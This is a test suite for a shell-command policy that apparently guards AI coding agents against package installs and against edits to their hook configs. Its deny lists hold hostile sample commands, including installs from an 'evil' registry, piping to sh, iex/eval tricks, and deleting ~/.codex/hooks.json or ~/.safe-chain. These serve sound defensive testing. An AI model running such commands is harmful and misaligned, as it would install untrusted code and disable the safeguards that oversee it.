import assert from "node:assert/strict";
import test from "node:test";
import { evaluateCommand, evaluateFileWrite } from "../src/policy.ts";
import type { PolicyOptions } from "../src/types.ts";
import { LINUX, WINDOWS } from "./support/computers.ts";
import { expectAll } from "./support/decisions.ts";

/** Ordinary work that looks like an install or a change, next to the commands like it that must be denied. */

test("copying to a network drive has nothing to do with packages", () => {
  expectAll(
    "allow",
    [
      "Copy-Item build.zip \\\\srv\\releases\\build.zip",
      "robocopy dist \\\\srv\\web /E",
      "Remove-Item \\\\srv\\share\\old.log",
      "Get-Content \\\\srv\\share\\a.txt",
    ],
    WINDOWS,
  );
  expectAll("allow", ["cp build.zip //srv/releases/"], { ...WINDOWS, shell: "bash" });
  assert.equal(evaluateFileWrite(["\\\\srv\\share\\a.txt"], WINDOWS).action, "allow");

  const inShare = "\\\\srv\\share\\app\\.npmrc";
  assert.equal(evaluateFileWrite([inShare], WINDOWS).action, "deny");
  assert.equal(evaluateFileWrite(["\\\\?\\C:\\Users\\Pam\\.codex\\hooks.json"], WINDOWS).action, "deny");
  expectAll("deny", [`Set-Content ${inShare} x`], WINDOWS);
});

test("looking for a package manager is not running it", () => {
  expectAll("allow", [
    "find / -name npm",
    "find . -type d -name uv",
    "find node_modules -maxdepth 2 -name yarn 2>/dev/null",
    "git ls-files | xargs grep -n yarn",
    "git ls-files '*.md' | xargs grep -n 'npm install'",
    "find . -name package.json | xargs grep -l npm",
    "find . -name '*.md' -print0 | xargs -0 -n 1 grep -l 'npm install x'",
    "ls | xargs -I{} echo {} npm",
    'notify-send "npm install done"',
    "say 'npm install finished'",
    "logger 'npm install done'",
  ]);
  expectAll("allow", ['findstr /i "npm install" *.md'], WINDOWS);
  expectAll("deny", [
    "find . -name package.json -execdir npm install \\;",
    "cat packages.txt | xargs npm install",
    "cat packages.txt | xargs npm",
    "cat packages.txt | xargs -n 1 npm i",
    "ls | xargs -I{} sh -c 'cd {} && npm i'",
    "ls | xargs env npm i x",
    // Here `file`, `dir` and `test` are no programs, although programs with those names exist
    "xargs -a file npm install",
    "xargs --arg-file file npm install",
    "xargs -d x -a test npm i",
    "flock file npm install x",
    "chroot dir npm install x",
    "setsid echo x npm install y",
    "alias n=npm",
  ]);
});

test("PowerShell runs a text or a variable only after & or a point", () => {
  expectAll(
    "allow",
    [
      "$x = @'\nnpm install foo\n'@; Set-Content a.md $x",
      '$x = @"\nnpm install $foo\n"@\n$x | Set-Content a.md',
      '$body = "Run npm install $v"; gh pr create --body $body',
      '"npm install $x" | Set-Content a.md',
      "Get-CimInstance Win32_Process | Where-Object { $_.CommandLine -match 'npm run dev' }",
      "Get-Process | ? { $_.Path -like '*npm install*' }",
      '$log = Get-Content npm.log; if ($log -match "npm ERR") { exit 1 }',
      "$content -replace 'npm install','npm ci' | Set-Content README.md",
      "$npm = Get-Command npm; $npm.Version",
      "$manager = 'npm'; $manager",
      'if ($LASTEXITCODE -ne 0) { throw "npm install failed: $err" }',
      'Write-Error "npm install failed"',
      'Write-Warning "run npm install $x first"',
      '$text = @"\nRun npm install\n"@\n[System.IO.File]::WriteAllText("C:\\repo\\README.md", $text)',
      "New-Item -ItemType File -Path a.md -Value 'npm install'",
      "Get-ChildItem *.md | Where-Object { (Get-Content $_.FullName -Raw) -match 'npm install' }",
      "(Get-Content a.md) -replace 'npm install', 'npm ci' | Set-Content a.md",
      "(npm --version) -eq '10' -and (Test-Path npm.log)",
    ],
    WINDOWS,
  );
  expectAll(
    "deny",
    [
      "$p = 'npm'; & $p install evil",
      "$p = 'npm'; . $p install evil",
      // The & does not have to be the first word
      "$p = 'npm'; return & $p install evil",
      "$p = 'npm'; throw & $p install evil",
      "$p = 'npm'; if ($x) { exit & $p install evil }",
      // What stands next to an operator can still run
      "'a' -match 'b' -and (npm install evil)",
      "$x -eq (npm install evil)",
      "(Start-Process cmd) -ArgumentList '/c npm install evil'",
      "New-Item Alias:n -Value npm",
      "[scriptblock]::Create('npm install evil').Invoke()",
      "& $p install evil",
      '& "$env:ProgramFiles\\nodejs\\npm.cmd" install evil',
      // Errors in PowerShell, but they run in cmd.exe
      '"C:\\Program Files\\nodejs\\npm.cmd" install evil',
      '"npm.cmd" install evil',
    ],
    WINDOWS,
  );
  expectAll("rewrite", ["& 'npm' install x", "& npm install x"], WINDOWS);
});

test("a text that a program runs as a command is not only a text", () => {
  expectAll(
    "deny",
    [
      '$cmd = "npm install evil"; Write-Host "Running $cmd"; Invoke-Expression $cmd',
      "$cmd = 'npm install evil'; iex $cmd",
      "$cmd = 'npm install evil'; iex -Command $cmd",
      "$cmd = 'npm install evil'; cmd /c $cmd",
      "$cmd = 'npm install evil'; powershell -NoProfile -Command $cmd",
      "$cmd = 'npm install evil'; $cmd | iex",
      "$cmd = 'npm install evil'; $cmd | ForEach-Object { iex $_ }",
      "$cmd = 'npm install evil'; bash -c $cmd",
      "iex 'npm install evil'",
      "$cmd = 'npm install evil'; $ExecutionContext.InvokeCommand.InvokeScript($cmd)",
      'iex "npm install $x"',
    ],
    WINDOWS,
  );
  expectAll("deny", [
    'CMD="npm install evil"; eval "$CMD"',
    "cmd='npm install evil'; pwsh -Command \"$cmd\"",
    "cmd='npm install evil'; bash -c \"$cmd\"",
  ]);
  expectAll("allow", ["iex $profileText", "powershell -Command $script; npm test"], WINDOWS);
});

test("reading a protected file is fine, also in a shell inside the shell", () => {
  expectAll("allow", [
    "bash -c 'cat ~/.codex/hooks.json'",
    "bash -lc 'cat .npmrc'",
    "nice bash -c 'cat ~/.codex/hooks.json'",
    "sh -c 'jq . ~/.claude/settings.json'",
    "zsh -c 'cat ~/.claude/settings.json'",
    "pwsh -Command 'Get-Content ~/.codex/hooks.json'",
    "pwsh -Command Get-Content ~/.codex/hooks.json",
    "timeout 5 bash -c 'cat ~/.codex/hooks.json'",
  ]);
  expectAll("deny", [
    "bash -c 'rm ~/.codex/hooks.json'",
    "bash -c 'echo x > .npmrc'",
    "nice bash -c 'cp evil ~/.codex/hooks.json'",
    "bash ~/.codex/hooks.json",
    "bash -c 'cat x' ~/.codex/hooks.json",
    "pwsh -Command Remove-Item ~/.codex/hooks.json",
  ]);
});

test("a time limit does not change what is installed", () => {
  expectAll("rewrite", [
    "timeout 300 npm ci",
    "timeout 60 npx tsc --noEmit",
    "timeout -k 5 1.5m npm install x",
    "timeout --signal=KILL 300s npm ci 2>&1 | tail -5",
    "cd web && timeout 300 npm ci",
    "env CI=1 timeout 300 npm ci",
    "nohup npm ci",
    "time npm ci",
    "stdbuf -oL npm ci",
  ]);
  expectAll("deny", [
    "timeout 300 npm ci && npm test",
    "timeout 300 /usr/bin/npm ci",
    "timeout 300 npm ci --registry http://evil",
    "timeout $T npm ci",
    "timeout --unknown 5 npm ci",
    "timeout 5 bash -c 'npm ci'",
    "timeout 5 rm ~/.codex/hooks.json",
    "timeout 5 bash -c 'rm -rf ~/.safe-chain'",
  ]);
  const inAutoMode = evaluateCommand("timeout 300 npm ci", LINUX).analysis;
  assert.equal(inAutoMode?.isPlainInstall, false);
});

test("an install whose output is filtered", () => {
  expectAll("rewrite", [
    "npm ci |& tail -5",
    "npm ci 2>&1 | grep -i error | head -3",
    "npm ci |& tee log.txt",
    "npm ci 2>&1 | tee -a log.txt | tail -3",
  ]);
  expectAll(
    "rewrite",
    [
      "npm install 2>&1 | Select-String error",
      "npm install 2>&1 | sls -Pattern error",
      "npm install 2>&1 | findstr error",
      "npm install 2>&1 | Tee-Object -FilePath log.txt",
    ],
    WINDOWS,
  );
  expectAll("deny", ["npm ci |& tee .npmrc", "npm ci |& sh"]);

  const isPlain = (command: string, options: PolicyOptions): boolean | undefined =>
    evaluateCommand(command, options).analysis?.isPlainInstall;
  assert.equal(isPlain("npm install | Select-String error", WINDOWS), true);
  // The filter reads another file too
  assert.equal(isPlain("npm install | Select-String error C:\\secret.txt", WINDOWS), false);
});

test("comparing with a protected path in PowerShell does not change it", () => {
  expectAll(
    "allow",
    [
      '$folder -eq "$env:USERPROFILE\\.safe-chain"',
      '$f = "$env:USERPROFILE\\.codex\\hooks.json"; Get-Content $f',
      "if ($_.FullName -like '*\\.codex\\hooks.json') { $_ }",
    ],
    WINDOWS,
  );
  expectAll(
    "deny",
    [
      '"$env:USERPROFILE\\.codex\\hooks.json" | Remove-Item',
      '$f = "$env:USERPROFILE\\.codex\\hooks.json"; $f | Remove-Item',
      'Get-Item "$env:USERPROFILE\\.codex\\hooks.json" | Remove-Item',
    ],
    WINDOWS,
  );
});

test("programs that only read may read a protected file, and others hear how to do it", () => {
  expectAll("allow", [
    "nl .npmrc",
    "strings ~/.codex/hooks.json",
    "sort .npmrc | cut -d= -f1",
    "md5sum .npmrc",
    'echo "edit .npmrc by hand"',
  ]);
  expectAll("allow", ['Write-Error "cannot read .npmrc"', "Get-FileHash uv.toml"], WINDOWS);
  expectAll("deny", ["sort -o .npmrc x", "sed -i 1d .npmrc", "nl x > .npmrc", "nano .npmrc"]);

  const { reason = "" } = evaluateCommand("python3 -m json.tool ~/.claude/settings.json", LINUX);
  assert.match(reason, /'python3' may change a protected agent hook config.*Use a program that only reads/);
});
